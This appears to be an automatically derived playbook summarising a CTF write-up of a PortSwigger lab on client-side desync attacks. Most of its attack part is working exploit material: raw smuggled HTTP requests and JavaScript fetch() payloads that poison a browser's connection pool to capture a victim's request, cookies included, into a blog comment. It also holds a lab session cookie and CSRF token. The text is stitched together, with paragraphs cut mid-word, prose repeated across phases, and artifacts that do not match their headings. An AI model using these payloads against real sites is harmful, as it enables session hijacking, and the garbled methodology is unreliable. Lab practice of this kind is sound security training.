# Client-side desync

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-163488E8B123A411`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-20/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-20/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `csrf`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Client-side desync! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★★★★☆

## Concept

Once you've identified a suitable vector using Burp, it's important to confirm that you can replicate the desync in a browser. Browser requirements: To reduce the chance of any interference and ensure that your test simulates an arbitrary victim's browser as closely as possible: Use a browser that is not proxying traffic through Burp Suite - using any HTTP proxy can have a significant impact on the success of your attacks. We recommend Chrome as its developer tools provide some useful troubleshooting features. Disable any browser extensions. 1. Go to the site from which you plan to launch the attack on the victim. This must be on a different domain to the vulnerable site and be accessed over

## Objective

Reproduce the documented solution for Client-side desync and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Probing for client-side desync vectors
- Probing for client-side desync vectors (command 2)
- Confirming the desync vector in Burp
- Building a proof of concept in a browser

## Tools

burpsuite

## Phases

### analysis: Probing for client-side desync vectors

The first step in testing for client-side desync vulnerabilities is to identify or craft a request that causes the server to ignore the Content-Length header. The simplest way to probe for this behavior is by sending a request in which the specified Content-Length is longer than the actual body: If the request just hangs or times out, this suggests that the server is waiting for the remaining bytes promised by the headers. If you get an immediate response, you've potentially found a CSD vector.

Documented artifact:
Referer: https://evil-user.net/?%00
Content-Type: application/x-www-form-urlencoded; charset=null, boundary=x

### analysis: Probing for client-side desync vectors (command 2)

The first step in testing for client-side desync vulnerabilities is to identify or craft a request that causes the server to ignore the Content-Length header. The simplest way to probe for this behavior is by sending a request in which the specified Content-Length is longer than the actual body: If the request just hangs or times out, this suggests that the server is waiting for the remaining bytes promised by the headers. If you get an immediate response, you've potentially found a CSD vector.

Documented artifact:
GET /%2e%2e%2f HTTP/1.1

### analysis: Confirming the desync vector in Burp

It's important to note that some secure servers respond without waiting for the body but still parse it correctly when it arrives. Other servers don't handle the Content-Length correctly but close the connection immediately after responding, making them unexploitable. To filter these out, try sending two requests down the same connection to see if you can use the body of the first request to affect the response to the second one, just like you would when probing for CL.0 request smuggling. To te

Documented artifact:
POST / HTTP/1.1
Host: 0a4e001d034e42f3c08d2ca2007200bf.h1-web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 30

GET /404pls HTTP/1.1
X-Foo: x

### analysis: Building a proof of concept in a browser

Once you've identified a suitable vector using Burp, it's important to confirm that you can replicate the desync in a browser. Browser requirements: To reduce the chance of any interference and ensure that your test simulates an arbitrary victim's browser as closely as possible: Use a browser that is not proxying traffic through Burp Suite - using any HTTP proxy can have a significant impact on the success of your attacks. We recommend Chrome as its developer tools provide some useful troublesho

```js
fetch('https://vulnerable-website.com/vulnerable-endpoint', {
    method: 'POST',
    body: 'GET /hopefully404 HTTP/1.1\r\nFoo: x', // malicious prefix
    mode: 'no-cors', // ensures the connection ID is visible on the Network tab
    credentials: 'include' // poisons the "with-cookies" connection pool
}).then(() => {
    location = 'https://vulnerable-website.com/' // uses the poisoned connection
})
```

### analysis: Handling redirects

As we've mentioned already, requests to endpoints that trigger server-level redirects are a common vector for client-side desyncs. When building an exploit, this presents a minor obstacle because browsers will follow this redirect, breaking the attack sequence. Thankfully, there's an easy workaround. By setting the mode: 'cors' option for the initial request, you can intentionally trigger a CORS error, which prevents the browser from following the redirect. You can then resume the attack sequenc

```js
fetch('https://vulnerable-website.com/redirect-me', {
    method: 'POST',
    body: 'GET /hopefully404 HTTP/1.1\r\nFoo: x',
    mode: 'cors',
    credentials: 'include'
}).catch(() => {
    location = 'https://vulnerable-website.com/'
})
```

### analysis: Handling redirects (command 2)

As we've mentioned already, requests to endpoints that trigger server-level redirects are a common vector for client-side desyncs. When building an exploit, this presents a minor obstacle because browsers will follow this redirect, breaking the attack sequence. Thankfully, there's an easy workaround. By setting the mode: 'cors' option for the initial request, you can intentionally trigger a CORS error, which prevents the browser from following the redirect. You can then resume the attack sequenc

```js
fetch('https://0a4e001d034e42f3c08d2ca2007200bf.h1-web-security-academy.net/', {
    method: 'POST',
    body: 'GET /404pls HTTP/1.1\r\nX-Foo: x', // malicious prefix
    mode: 'cors', // ensures the connection ID is visible on the Network tab
    credentials: 'include' // poisons the "with-cookies" connection pool
}).catch(() => {
        fetch('https://0a4e001d034e42f3c08d2ca2007200bf.h1-web-security-academy.net', {
        mode: 'no-cors',
        credentials: 'include'
    })
})
```

### exploitation: Exploiting client-side desync vulnerabilities

Once you've found a suitable vector and confirmed that you can successfully cause the desync in a browser, you're ready to start looking for exploitable gadgets. After fumbling around in the home page, we can view other posts: And we can leave some comments! Let's try to leave a comment: Burp Suite HTTP history: When we clicked the "Post Comment" button, it'll send a POST request to /en/post/comment, with parameter csrf, postId, comment, name, email, website, and cookie session, _lab_analytics.

Documented artifact:
POST / HTTP/1.1
Host: 0a4e001d034e42f3c08d2ca2007200bf.h1-web-security-academy.net
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 30

POST /en/post/comment HTTP/1.1
Host: 0a4e001d034e42f3c08d2ca2007200bf.h1-web-security-academy.net
Cookie: session=E4JOQg3Yw8TCcboDgbxPSXniXUhi3xPV; _lab_analytics=byZLPF2FM2lpAH83Zz10U7gegQLjKUOJ5EqrlWt6lJSDmy1MspH8ivSU2LDwwlBnQyc4KKombwOqK47ap4jiLqNvYPXKRYhK2TvoyMHnw0HQw8boBEskuySc50lCaIr0K2oOceavIp2n7qn6YKkLoAtfdcsvl7IMwNbJnpZXuK2cIdQ6VXMo6NNQU9AdPMPwJg3tEV0pPMNvg5LNiDDkng8HIOaZDWXrZdKN638WfavVs3dqnxIXalYJZ9qunper
Content-Length: 300
Content-Type: x-www-form-urlencoded
Connection: keep-alive

csrf=ad2JMc779PxfzUrbiVP2FIz4QrGCCwt3&postId=2&name=tester&email=test%40test.com&website=&comment=

### exploitation: Exploiting client-side desync vulnerabilities (command 2)

Once you've found a suitable vector and confirmed that you can successfully cause the desync in a browser, you're ready to start looking for exploitable gadgets. After fumbling around in the home page, we can view other posts: And we can leave some comments! Let's try to leave a comment: Burp Suite HTTP history: When we clicked the "Post Comment" button, it'll send a POST request to /en/post/comment, with parameter csrf, postId, comment, name, email, website, and cookie session, _lab_analytics.

Documented artifact:
GET /capturer HTTP/1.1
Host: 0a4e001d034e42f3c08d2ca2007200bf.h1-web-security-academy.net

### exploitation: Exploiting client-side desync vulnerabilities (command 3)

Once you've found a suitable vector and confirmed that you can successfully cause the desync in a browser, you're ready to start looking for exploitable gadgets. After fumbling around in the home page, we can view other posts: And we can leave some comments! Let's try to leave a comment: Burp Suite HTTP history: When we clicked the "Post Comment" button, it'll send a POST request to /en/post/comment, with parameter csrf, postId, comment, name, email, website, and cookie session, _lab_analytics.

```js
fetch('https://0a4e001d034e42f3c08d2ca2007200bf.h1-web-security-academy.net/', {
    method: 'POST',
    body: 'POST /en/post/comment HTTP/1.1\r\nHost: 0a4e001d034e42f3c08d2ca2007200bf.h1-web-security-academy.net\r\nCookie: session=E4JOQg3Yw8TCcboDgbxPSXniXUhi3xPV; _lab_analytics=byZLPF2FM2lpAH83Zz10U7gegQLjKUOJ5EqrlWt6lJSDmy1MspH8ivSU2LDwwlBnQyc4KKombwOqK47ap4jiLqNvYPXKRYhK2TvoyMHnw0HQw8boBEskuySc50lCaIr0K2oOceavIp2n7qn6YKkLoAtfdcsvl7IMwNbJnpZXuK2cIdQ6VXMo6NNQU9AdPMPwJg3tEV0pPMNvg5LNiDDkng8HIOaZDWXrZdKN638WfavVs3dqnxIXalYJZ9qunper\r\nContent-Length: 300\r\nContent-Type: x-www-form-urlencoded\r\nConnection: keep-alive\r\n\r\ncsrf=ad2JMc779PxfzUrbiVP2FIz4QrGCCwt3&postId=2&name=tester&email=test@test.com&website=&comment=', // malicious prefix
    mode: 'cors', // ensures the connection ID is visible on the Network tab
    credentials: 'include' // poisons the "with-cookies" connection pool
}).catch(() => {
        fetch('https://0a4e001d034e42f3c08d2ca2007200bf.h1-web-security-academy.net', {
        mode: 'no-cors',
        credentials: 'include'
    })
})
```

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-20/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-20/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
